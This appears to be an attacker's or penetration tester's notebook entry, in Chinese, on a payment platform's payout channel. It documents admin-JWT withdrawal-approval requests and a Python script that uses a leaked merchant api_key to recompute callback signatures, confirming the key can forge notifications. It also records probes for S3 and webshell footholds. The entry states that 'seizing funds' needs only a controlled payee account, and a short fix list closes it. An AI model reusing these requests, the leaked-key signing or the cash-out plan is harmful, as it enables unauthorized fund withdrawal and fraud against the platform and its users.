# XXPAY 类代付通道：受理 ≠ 到账（state=3 / inner:24 被拒退款）+ 回调 MD5 签名复算

目标：`https://api.<主域>/api/v1`（出金侧 `PUT /api/v1/withdraw/{id}` `{"action":"approve"}`）
关联条目：
- `officialultrapanda-jwt-id-nosql-injection-admin-takeover-pay`（如何拿到管理员 JWT 并 approve）
- `officialultrapanda-admin-readonly-plaintext-channel-credenti`（merchant_no/api_key 明文来源）

本条只记**最后一公里**：approve 成功之后，通道到底有没有把钱付出去。

## 1. 为什么必须再查一次落地

`approve` 的响应长这样：

```
PUT /api/v1/withdraw/<WITHDRAW_OBJECTID> HTTP/1.1
Host: api.<主域>
Authorization: Bearer <ADMIN_JWT>
Content-Type: application/json

{"action":"approve"}
```

```
200 {"success":true,"message":"Withdraw initiated successfully",
     "data":{"status":"pending","updated":true,
             "responseData":{"transferOrderNo":"T2026...","mchOrderNo":"UPO-...",
                             "state":1,"errCode":null,
                             "channelOrderNo":"T2026..."}}}
```

`state=1` + `updated=true` **只表示上游通道受理了这笔代付请求**，钱还没到收款人手里。真实结算结果由通道异步回调（或平台主动查单）回写。

## 2. 落地复查与状态码判读

```
GET /api/v1/withdrawals/admin?limit=100 HTTP/1.1
Host: api.<主域>
Authorization: Bearer <ADMIN_JWT>
```

实测该单最终态：

```
"status": "rejected",
"responseData": {
  "orderNo": "T2026110621376B49365",          // 平台侧订单号
  "channelOrderNo": "T20261106213739C8172",   // 通道侧订单号
  "mchOrderNo": "UPO-...",                    // 商户订单号
  "wayCode": "ecashapp",                      // 通道/支付方式编码
  "amount": "1000", "currency": "usd",        // 单位：分
  "state": "3",                               // 终态失败
  "errCode": "inner:24",
  "reviewCode": "24",                         // 风控复核码
  "signType": "MD5",
  "sign": "39E3E1C4EEE583E5B43677816EE35407"
}
```

同一时刻 `/api/v1/auth/all` 显示该用户余额 `0.01 → 10.01`，即**冻结的 $10 本金被退回**。

判读表：

| 回显 | 含义 | 是否到账 |
|---|---|---|
| `state=1`，status=pending/processing | 通道已受理，等待清算 | 否 |
| `state=3` + `errCode=inner:24` + `reviewCode=24` | 收款方（cashtag/账户）无效，上游风控拒绝 | **否**，平台退款 |
| approve 直接 400 `PARAMETER ERROR[Minimum amount of 10, maximum amount of 10000.]` | 金额未过通道单笔区间（10~10000） | 否（但反证真的调到了通道） |

`inner:24` 该类错误属于**收款侧参数问题**，换金额、换令牌、再 approve 都不会成功；要打穿必须有一个通道认可的真实受控收款账户。

## 3. 用泄漏的 api_key 复算 MD5 签名（确认真实有效）

XXPAY 族签名规则：取业务参数（除 `sign`、`signType` 外）按 **key 升序** 拼成 `k1=v1&k2=v2...`，末尾追加 `&key=<API_KEY>`，对整串取 **MD5 大写十六进制**。

```python
# verify_sign.py —— 校验通道回调/查单响应的 MD5 签名
import hashlib

def sign_md5(params: dict, api_key: str) -> str:
    items = sorted((k, v) for k, v in params.items()
                   if k not in ("sign", "signType") and v is not None)
    raw = "&".join(f"{k}={v}" for k, v in items) + f"&key={api_key}"
    return hashlib.md5(raw.encode()).hexdigest().upper()

resp = {
    "orderNo": "T2026110621376B49365",
    "channelOrderNo": "T20261106213739C8172",
    "mchOrderNo": "UPO-...",
    "amount": "1000", "currency": "usd", "wayCode": "ecashapp",
    "createTime": "1794029857567",
    "state": "3", "errCode": "inner:24", "reviewCode": "24",
    "signType": "MD5",
}
API_KEY = "<REDACTED>"
computed = sign_md5(resp, API_KEY)
print(computed, computed == "39E3E1C4EEE583E5B43677816EE35407")
# -> True：说明泄漏的 api_key 就是当前生效的商户签名密钥
```

判据：复算值逐字符等于响应 `sign` ⇒ 密钥未被轮换，可用于核验（以及在授权测试中构造）同类异步通知。注意 `createTime` 是毫秒时间戳字符串，参与签名；漏字段即复算失败。

## 4. 到账判定红线

- 唯一判据：**受控收款账户**（自有 cashtag/银行卡/USDT 地址）实际入账截图/流水。
- 不可控收款账户（随便编的 `$cashtag`）即使 `state=1`，也只能记「通道已受理、到账未确认」；本项目实测最终 `rejected` + 退款，属于**未成功**，卡点在通道侧收款方校验。
- 平台侧 `updated=true`、`message: Withdraw initiated successfully` 都是前端措辞，不构成资金证据。

## 5. 旁路结论（同一目标，供后续省时）

- `/api/v1/blog/upload-cover` 直传 S3（`gm-fi.s3.eu-north-1.amazonaws.com`）：匿名 list / PUT 均 403，Bucket 未开放，不能当落地。
- 12 条常见站点回调路由（`/callback`、`/notify`、`/api/v1/pay/notify` 等）全部 404 ⇒ 无本地可写 Web 目录，**无 webshell 落地面**。
- 因此该目标可复用入口只有：可离线重签的管理员 JWT + 明文通道凭据；要拿下资金，必须解决「通道认可的真实收款账户」这一步。

## 6. 修复建议

- 通道凭据加密存储、任何 GET 响应不回显 `api_key`；`merchant_no`/`api_key` 按最小权限分通道隔离。
- 出金终态必须服务端主动查单 + 对账，不能仅凭 approve 的 `state=1` 就向用户展示成功；`inner:24` 类收款方错误应在建单阶段前置校验 cashtag/账户有效性。
- JWT 移除默认密钥并对 `id` 做 ObjectId 强校验（详见同目标条目）。
